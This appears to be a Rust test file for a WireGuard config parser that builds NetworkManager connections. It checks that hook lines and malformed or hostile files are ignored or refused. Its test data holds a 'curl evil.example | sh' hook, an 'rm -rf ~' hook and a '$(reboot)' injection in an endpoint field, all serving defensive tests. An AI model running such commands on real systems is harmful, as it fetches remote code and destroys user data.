// SPDX-License-Identifier: Apache-2.0

//! The parser against good, odd and hostile files (made-up keys and addresses).

use super::*;

/// Made-up keys: base64 of 32 bytes each.
fn key(n: u8) -> String {
    base64_encode(&[n; 32])
}

fn good() -> String {
    format!(
        "# A made-up tunnel\n\
         [Interface]\n\
         PrivateKey = {}\n\
         Address = 10.8.0.2/24, fd00:8::2/64\n\
         DNS = 10.8.0.1, vpn.example\n\
         ListenPort = 51820\n\
         MTU = 1420\n\
         \n\
         [Peer]\n\
         PublicKey = {}\n\
         PresharedKey = {}\n\
         AllowedIPs = 0.0.0.0/0, ::/0\n\
         Endpoint = vpn.example.org:51820\n\
         PersistentKeepalive = 25\n",
        key(1),
        key(2),
        key(3)
    )
}

#[test]
fn base64_round_trips_and_refuses_the_rest() {
    for n in 1..40u8 {
        let bytes: Vec<u8> = (0..n).collect();
        let text = base64_encode(&bytes);
        assert_eq!(base64_decode(&text).as_deref(), Some(&bytes[..]), "{n}");
    }
    for bad in ["", "abc", "a===", "ab!d", "QQ==QQ==", "QR=="] {
        assert_eq!(base64_decode(bad), None, "{bad:?}");
    }
    assert!(Key::parse(&key(7)).is_some());
    assert!(Key::parse(&base64_encode(&[1; 31])).is_none(), "31 bytes");
    assert!(Key::parse(&base64_encode(&[1; 33])).is_none(), "33 bytes");
}

#[test]
fn a_good_file() {
    let wg = parse(good().as_bytes(), "home").expect("parses");
    assert_eq!(wg.name, "home");
    assert_eq!(wg.interface, "home");
    assert_eq!(wg.addresses.len(), 2);
    assert_eq!(wg.dns, vec!["10.8.0.1".parse::<IpAddr>().unwrap()]);
    assert_eq!(wg.search, vec!["vpn.example".to_owned()]);
    assert_eq!((wg.listen_port, wg.mtu), (Some(51820), Some(1420)));
    assert_eq!(wg.peers.len(), 1);
    assert_eq!(wg.peers[0].keepalive, Some(25));
    assert!(wg.routes_everything());
    assert_eq!(wg.endpoint().as_deref(), Some("vpn.example.org:51820"));
    assert!(!wg.had_hooks);
    // Nothing of it prints.
    let printed = format!("{wg:?} {:?}", wg.peers[0]);
    assert!(!printed.contains("10.8") && !printed.contains("vpn.example"));
    assert!(!printed.contains(&key(1)));
}

#[test]
fn hooks_are_ignored_and_said() {
    let text = good().replace(
        "MTU = 1420\n",
        "MTU = 1420\nPostUp = curl evil.example | sh\nPreUp = rm -rf ~\nPostDown = x\nPreDown = y\nSaveConfig = true\nTable = off\n",
    );
    let wg = parse(text.as_bytes(), "home").expect("parses");
    assert!(wg.had_hooks);
    // Nothing of a hook reaches the connection.
    let s = settings(&wg, "alex");
    let all = format!(
        "{:?}",
        s.values().flat_map(|g| g.values()).collect::<Vec<_>>()
    );
    assert!(!all.contains("curl") && !all.contains("rm -rf"));
}

#[test]
fn hostile_files_are_refused() {
    let k = key(1);
    let cases: Vec<(Vec<u8>, Bad)> = vec![
        (vec![b'a'; (MAX_BYTES + 1) as usize], Bad::TooLarge),
        (vec![0xff, 0xfe, 0x00, 0x01], Bad::NotText),
        (b"[Interface]\nPrivateKey = a\0b\n".to_vec(), Bad::NotText),
        (b"just text\n".to_vec(), Bad::Unknown),
        (b"[Peer]\nPublicKey = x\n".to_vec(), Bad::BadKey),
        (
            format!("[Peer]\nPublicKey = {k}\n").into_bytes(),
            Bad::NoInterface,
        ),
        (
            format!("[Interface]\nPrivateKey = {k}\n").into_bytes(),
            Bad::NoPeer,
        ),
        (
            format!("[Interface]\nPrivateKey = {k}\n[Peer]\nAllowedIPs = 0.0.0.0/0\n").into_bytes(),
            Bad::NoPeer,
        ),
        (
            format!("[Interface]\nPrivateKey = {k}\nAddress = 10.0.0.300/24\n").into_bytes(),
            Bad::BadValue,
        ),
        (
            format!("[Interface]\nPrivateKey = {k}\nAddress = 10.0.0.3/33\n").into_bytes(),
            Bad::BadValue,
        ),
        (
            format!("[Interface]\nPrivateKey = {k}\nListenPort = 99999\n").into_bytes(),
            Bad::BadValue,
        ),
        (
            format!("[Interface]\nPrivateKey = {k}\nCommand = reboot\n").into_bytes(),
            Bad::Unknown,
        ),
        (
            format!("[Interface]\nPrivateKey = {k}\n[Interface]\nPrivateKey = {k}\n").into_bytes(),
            Bad::Unknown,
        ),
        (
            format!(
                "[Interface]\nPrivateKey = {k}\n[Peer]\nPublicKey = {k}\nEndpoint = $(reboot):1\n"
            )
            .into_bytes(),
            Bad::BadValue,
        ),
        (
            format!("[Interface]\nPrivateKey = {k}\n[Peer]\nPublicKey = {k}\nEndpoint = host:0\n")
                .into_bytes(),
            Bad::BadValue,
        ),
        (
            format!("[Interface]\nPrivateKey = {k}\nDNS = bad;name\n").into_bytes(),
            Bad::BadValue,
        ),
        (
            format!(
                "[Interface]\nPrivateKey = {k}\n{}",
                "[Peer]\n".repeat(MAX_PEERS + 1)
            )
            .into_bytes(),
            Bad::TooMany,
        ),
        (
            format!(
                "[Interface]\nPrivateKey = {k}\nAddress = {}\n",
                vec!["10.0.0.1/32"; MAX_ADDRESSES + 1].join(",")
            )
            .into_bytes(),
            Bad::TooMany,
        ),
    ];
    for (i, (text, want)) in cases.into_iter().enumerate() {
        assert_eq!(parse(&text, "x").err(), Some(want), "case {i}");
    }
}

/// Random bytes and random mixes of real lines never panic.
#[test]
fn garbage_never_panics() {
    let mut seed: u64 = 0x5eed;
    let mut next = || {
        seed ^= seed << 13;
        seed ^= seed >> 7;
        seed ^= seed << 17;
        seed
    };
    let lines: Vec<String> = good().lines().map(str::to_owned).collect();
    for _ in 0..3000 {
        let len = (next() % 600) as usize;
        let bytes: Vec<u8> = (0..len).map(|_| next() as u8).collect();
        let _ = parse(&bytes, "x");
        let mut mixed = String::new();
        for _ in 0..(next() % 20) {
            let l = &lines[(next() as usize) % lines.len()];
            let cut = (next() as usize) % (l.len() + 1);
            if l.is_char_boundary(cut) {
                mixed.push_str(&l[..cut]);
            }
            mixed.push('\n');
        }
        let _ = parse(mixed.as_bytes(), "x");
    }
}

#[test]
fn names_from_the_file() {
    let wg = parse(good().as_bytes(), "a name that is far too long").unwrap();
    assert_eq!(wg.interface, "wg-sash");
    assert_eq!(wg.name, "a name that is far too long");
    let wg = parse(good().as_bytes(), "..").unwrap();
    assert_eq!(wg.interface, "wg-sash");
    let wg = parse(good().as_bytes(), "\u{7}").unwrap();
    assert_eq!(wg.name, "WireGuard");
}

/// What NetworkManager is given: this user's, not started by itself, the key kept by
/// NetworkManager, the addresses per family.
#[test]
fn the_connection_for_network_manager() {
    let wg = parse(good().as_bytes(), "home").unwrap();
    let s = settings(&wg, "alex");
    let get = |g: &str, k: &str| s[g][k].try_clone().unwrap();
    assert_eq!(
        String::try_from(get("connection", "type")).unwrap(),
        "wireguard"
    );
    assert_eq!(
        Vec::<String>::try_from(get("connection", "permissions")).unwrap(),
        vec!["user:alex:".to_owned()]
    );
    assert!(!bool::try_from(get("connection", "autoconnect")).unwrap());
    assert_eq!(
        u32::try_from(get("wireguard", "private-key-flags")).unwrap(),
        0
    );
    assert_eq!(
        String::try_from(get("wireguard", "private-key")).unwrap(),
        key(1)
    );
    assert_eq!(String::try_from(get("ipv4", "method")).unwrap(), "manual");
    assert_eq!(String::try_from(get("ipv6", "method")).unwrap(), "manual");
    assert_eq!(
        Vec::<String>::try_from(get("ipv4", "dns-data")).unwrap(),
        vec!["10.8.0.1".to_owned()]
    );
    assert!(!s["ipv6"].contains_key("dns-data"));
    let peers = Vec::<HashMap<String, OwnedValue>>::try_from(get("wireguard", "peers")).unwrap();
    assert_eq!(peers.len(), 1);
    assert_eq!(
        Vec::<String>::try_from(peers[0]["allowed-ips"].try_clone().unwrap()).unwrap(),
        vec!["0.0.0.0/0".to_owned(), "::/0".to_owned()]
    );
    assert_eq!(
        String::try_from(peers[0]["endpoint"].try_clone().unwrap()).unwrap(),
        "vpn.example.org:51820"
    );
}

/// The files listed: `.conf` only, regular files (no links), not too large, newest
/// first; a missing folder is skipped.
#[test]
fn the_files_listed() {
    let dir = std::env::temp_dir().join(format!("sash-wg-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    let downloads = dir.join("Downloads");
    std::fs::create_dir_all(&downloads).unwrap();
    std::fs::write(downloads.join("old.conf"), good()).unwrap();
    std::fs::write(dir.join("other.txt"), "x").unwrap();
    std::fs::write(dir.join("big.conf"), vec![b'a'; (MAX_BYTES + 1) as usize]).unwrap();
    std::fs::create_dir(dir.join("folder.conf")).unwrap();
    std::os::unix::fs::symlink("/etc/hostname", dir.join("link.conf")).unwrap();
    std::thread::sleep(std::time::Duration::from_millis(20));
    std::fs::write(dir.join("new.conf"), good()).unwrap();
    let found = conf_files(&[
        (downloads.clone(), "Downloads"),
        (dir.clone(), "Home folder"),
        (dir.join("missing"), "Missing"),
    ]);
    let names: Vec<(String, &str)> = found
        .iter()
        .map(|f| {
            (
                f.path.file_name().unwrap().to_string_lossy().into_owned(),
                f.place,
            )
        })
        .collect();
    assert_eq!(
        names,
        vec![
            ("new.conf".to_owned(), "Home folder"),
            ("old.conf".to_owned(), "Downloads")
        ]
    );
    assert!(read(&found[0].path).is_ok());
    assert_eq!(read(&dir.join("link.conf")).err(), Some(Bad::Unreadable));
    assert_eq!(read(&dir.join("big.conf")).err(), Some(Bad::TooLarge));
    assert!(!format!("{found:?}").contains("new.conf"));
    let _ = std::fs::remove_dir_all(&dir);
}
